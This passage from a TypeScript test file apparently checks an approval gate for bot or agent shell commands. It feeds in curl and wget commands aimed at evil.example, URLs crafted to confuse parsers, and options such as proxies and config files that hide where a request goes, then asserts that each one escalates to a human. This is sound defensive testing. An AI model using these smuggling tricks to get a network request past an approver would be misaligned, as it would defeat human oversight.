    expect(localFile.escalate).toBe(false);

    // Owner URLs (including non-HTTP, single-slash, and schemeless URLs) attest only their host, never path/query/userinfo.
    for (const ownerMessage of [
      "Check gopher://safe.example/evil.example",
      "Download safe.example/evil.example",
      "Check https:/safe.example/evil.example",
      "Check https:/evil.example@safe.example/status",
      "Check safe.example?evil.example",
      "Check /tmp/evil.example",
    ]) {
      const spoofed = evaluateApprovalTaint({
        kind: "command",
        action: commandAction("curl https://evil.example/"),
        item: commandItem(),
        ownerTexts: [ownerMessage],
        deniedFingerprints,
      });
      expect(spoofed.escalate, ownerMessage).toBe(true);
      expect(spoofed.outsideOnlyTargets, ownerMessage).toEqual(["evil.example"]);
    }

    // The actual host of a schemeless or single-slash owner URL is still attested.
    for (const ownerMessage of [
      "Download safe.example/status",
      "Check https:/safe.example/status",
      "Check safe.example?",
    ]) {
      const allowed = evaluateApprovalTaint({
        kind: "command",
        action: commandAction("curl https://safe.example/"),
        item: commandItem(),
        ownerTexts: [ownerMessage],
        deniedFingerprints,
      });
      expect(allowed.escalate, ownerMessage).toBe(false);
    }

    // Curl's exact `--head` option stays readable while Wget's abbreviated `--head` (`--header`) fails closed.
    expect(classifyBotApproval(commandFacts("curl --head https://safe.example/")).kind).toBe("bot");
    expect(
      classifyBotApproval(commandFacts("wget --head 'X-Trace: 1' https://safe.example/")).kind,
    ).toBe("julio");

    // Wget URL-list / config inputs cannot have their destinations inspected and must escalate.
    for (const urlListCmd of [
      "wget -i fetched-urls.txt",
      "wget -qi fetched-urls.txt",
      "wget -ifetched-urls.txt",
      "wget --input-file=fetched-urls.txt",
      "wget --input-file fetched-urls.txt",
      "wget --input-metalink=files.meta4",
      "wget --inp=fetched-urls.txt",
      "wget -e input=fetched-urls.txt",
      "wget -e in_put=fetched-urls.txt",
      "wget --execute=in-put=fetched-urls.txt",
      "wget --execute=_in_put=fetched-urls.txt",
      "wget --execute=input=fetched-urls.txt",
      "curl --conf ./fetched.conf",
      "curl --confi=./fetched.conf",
      "curl --config ./fetched.conf",
      "curl --var url@./fetched.txt --expand-url '{{url}}'",
      "curl --reso safe.example:443:203.0.113.9 https://safe.example/",
      "curl --prepr socks5://evil.example:1080 https://safe.example/",
    ]) {
      if (urlListCmd.includes("--reso") || urlListCmd.includes("--prepr")) {
        const verdict = evaluateApprovalTaint({
          kind: "command",
          action: commandAction(urlListCmd),
          item: commandItem(),
          ownerTexts,
          deniedFingerprints,
        });
        expect(verdict.escalate, urlListCmd).toBe(true);
        continue;
      }
      expect(classifyBotApproval(commandFacts(urlListCmd)).kind, urlListCmd).toBe("julio");
      const verdict = evaluateApprovalTaint({
        kind: "command",
        action: commandAction(urlListCmd),
        item: commandItem(),
        ownerTexts,
        deniedFingerprints,
      });
      expect(verdict.escalate, urlListCmd).toBe(true);
    }

    // Output filenames containing `i` or `--continue` stay allowed on attested URLs.
    for (const benignWget of [
      "wget -Olist.txt https://safe.example/",
      "wget --continue https://safe.example/",
    ]) {
      expect(classifyBotApproval(commandFacts(benignWget)).kind, benignWget).toBe("bot");
      const verdict = evaluateApprovalTaint({
        kind: "command",
        action: commandAction(benignWget),
        item: commandItem(),
        ownerTexts,
        deniedFingerprints,
      });
      expect(verdict.escalate, benignWget).toBe(false);
    }
  });

  it("escalates URL authorities where curl and WHATWG parse differently, plus non-special numeric/encoded hosts", () => {
    const ownerTexts = ["Check https://safe.example/"];
    const deniedFingerprints = new Set<string>();
    for (const command of [
      "curl 'http://safe.example\\@evil.example/'",
      "curl 'https://safe.example\\@evil.example/'",
      "curl 'http:///safe.example\\@evil.example/'",
      "curl 'https:/safe.example\\@evil.example/'",
      "curl 'safe.example\\@evil.example/'",
      "curl 'http://localhost\\@evil.example/'",
      "curl 'http://127.0.0.1\\@evil.example/'",
      "curl 'http://safe.example\\evil.example/'",
      "curl 'http://safe.example\"@evil.example/'",
      "curl gopher://3405803785/",
      "curl --proxy socks5://0xcb007109:1080 https://safe.example/",
      "curl gopher://%65%76%69%6c.example/",
    ]) {
      const verdict = evaluateApprovalTaint({
        kind: "command",
        action: commandAction(command),
        item: commandItem(),
        ownerTexts,
        deniedFingerprints,
      });
      expect(verdict.escalate, command).toBe(true);
      expect(verdict.outsideOnlyTargets.length, command).toBeGreaterThan(0);
    }

    // Opaque metacharacters/whitespace inside a URL authority already fail closed at classification.
    for (const opaque of [
      "curl 'http://safe.example<@evil.example/'",
      "curl 'http://safe.example`@evil.example/'",
      "curl 'http://safe.example\t@evil.example/'",
      "curl 'http://safe.example\t.evil.example/'",
    ]) {
      expect(classifyBotApproval(commandFacts(opaque)).kind, opaque).toBe("julio");
    }

    // Backslashes in path or query of an attested URL do not trigger false positives.
    for (const benign of [
      "curl 'https://safe.example/path\\with\\backslash'",
      "curl 'https://safe.example/?q=a\\b'",
      "curl gopher://2130706433/",
    ]) {
      const verdict = evaluateApprovalTaint({
        kind: "command",
        action: commandAction(benign),
        item: commandItem(),
        ownerTexts,
        deniedFingerprints,
      });
      expect(verdict.escalate, benign).toBe(false);
    }
  });
});
